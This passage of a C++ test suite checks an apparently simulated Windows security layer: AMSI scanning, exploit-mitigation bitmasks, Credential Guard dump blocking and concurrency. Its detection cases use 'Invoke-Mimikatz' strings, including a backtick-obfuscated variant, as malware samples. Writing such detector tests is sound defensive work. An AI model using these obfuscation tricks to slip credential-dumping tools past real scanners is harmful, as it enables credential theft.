            scm.registerProduct(fwOff);
            TEST_ASSERT(scm.evaluateProviderHealth(static_cast<uint32_t>(SecurityProvider::All)) == 2u,
                        "POOR firewall must override SNOOZE antivirus under All mask");
            scm.registerProduct(avOrig);
            scm.registerProduct(fwOrig);
        }

        // 16b. Verify invalid Guard bitmask bits are masked out cleanly
        const uint32_t origMask = guard.getActivePoliciesBitmask();
        guard.enablePolicy(static_cast<MitigationPolicy>(0xFF000000u));
        TEST_ASSERT((guard.getActivePoliciesBitmask() & ~SentinelGuardManager::kValidMitigationMask) == 0u,
                    "Undefined mitigation bits must never pollute active bitmask");
        TEST_ASSERT(!guard.isPolicyEnabled(static_cast<MitigationPolicy>(0xFF000000u)),
                    "Undefined mitigation bits report disabled");

        // 16c. Concurrent 8-thread stress: AMSI UTF-8/UTF-16LE/obfuscated/admin-policy + Guard + CredGuard toggles + WSC
        std::atomic<bool> failed{false};
        constexpr int kThreads = 8;
        constexpr int kIters = 100;
        std::vector<std::thread> workers;
        workers.reserve(kThreads);
        for (int t = 0; t < kThreads; ++t) {
            workers.emplace_back([&, t]() {
                std::vector<uint8_t> u16Malware = {
                    0xFFu, 0xFEu,
                    'I', 0, 'n', 0, 'v', 0, 'o', 0, 'k', 0, 'e', 0, '-', 0,
                    'M', 0, 'i', 0, 'm', 0, 'i', 0, 'k', 0, 'a', 0, 't', 0, 'z', 0
                };
                for (int i = 0; i < kIters; ++i) {
                    ThreatDetection det;
                    switch ((t + i) % 5) {
                        case 0: {
                            AmsiResult r = amsi.scanBuffer(u16Malware.data(), u16Malware.size(), "u16.ps1", &det);
                            if (!AmsiResultIsMalware(r)) failed.store(true);
                            break;
                        }
                        case 1: {
                            AmsiResult r = amsi.scanString("In`vo`ke-Mi`mi`katz", "obf.ps1", &det);
                            if (!AmsiResultIsMalware(r)) failed.store(true);
                            break;
                        }
                        case 2: {
                            amsi.addAdminBlockedPattern("SentinelConcurrentBlockedToken");
                            (void)amsi.scanString("SentinelConcurrentBlockedToken", "pol.ps1", &det);
                            if (i % 10 == 0) amsi.clearAdminBlockedPatterns();
                            break;
                        }
                        case 3: {
                            guard.enablePolicy(MitigationPolicy::ArbitraryCodeGuard);
                            (void)guard.testMitigation(MitigationPolicy::ArbitraryCodeGuard, (i % 2) == 0);
                            guard.disablePolicy(MitigationPolicy::ArbitraryCodeGuard);
                            break;
                        }
                        default: {
                            cg.setLsaIsolated((i % 2) == 0);
                            cg.setVsmEnabled((i % 3) != 0);
                            std::string reason;
                            (void)cg.simulateMemoryDumpAttempt(static_cast<uint32_t>(500 + t), reason);
                            (void)scm.evaluateProviderHealth(static_cast<uint32_t>(SecurityProvider::All));
                            break;
                        }
                    }
                }
            });
        }
        for (auto& w : workers) w.join();

        // Restore clean default states after stress test
        amsi.clearAdminBlockedPatterns();
        cg.setVsmEnabled(true);
        cg.setLsaIsolated(true);
        cg.setPassTheHashProtected(true);
        guard.enablePolicy(MitigationPolicy::DEP);
        guard.enablePolicy(MitigationPolicy::ASLR);
        guard.enablePolicy(MitigationPolicy::ControlFlowGuard);
        guard.enablePolicy(MitigationPolicy::SEHOP);
        if ((origMask & static_cast<uint32_t>(MitigationPolicy::ArbitraryCodeGuard)) != 0) {
            guard.enablePolicy(MitigationPolicy::ArbitraryCodeGuard);
        } else {
            guard.disablePolicy(MitigationPolicy::ArbitraryCodeGuard);
        }

        TEST_ASSERT(!failed.load(), "All concurrent AMSI/Guard/CredGuard/WSC operations must succeed without races");

        // Verify CredGuard policy toggle determinism post-stress
        std::string reason;
        cg.setVsmEnabled(false);
        TEST_ASSERT(cg.simulateMemoryDumpAttempt(512, reason) && reason.empty(),
                    "Disabling VSM disables enclave dump block");
        cg.setVsmEnabled(true);
        cg.setLsaIsolated(false);
        TEST_ASSERT(cg.simulateMemoryDumpAttempt(512, reason) && reason.empty(),
                    "Disabling LSA isolation disables enclave dump block");
        cg.setLsaIsolated(true);
        TEST_ASSERT(!cg.simulateMemoryDumpAttempt(512, reason) && reason.find("ACCESS_DENIED") != std::string::npos,
                    "Re-enabling VSM + LSA isolation restores enclave shielding");

        std::cout << "  [PASS] High-contention 8-thread concurrency & policy toggle verification passed.\n";
    }

    std::cout << "\n========================================================================\n"
              << "[+] ALL 16 SENTINEL SECURITY SUITE TEST STAGES PASSED (100% SUCCESS)\n"
              << "========================================================================\n";
    return 0;
}
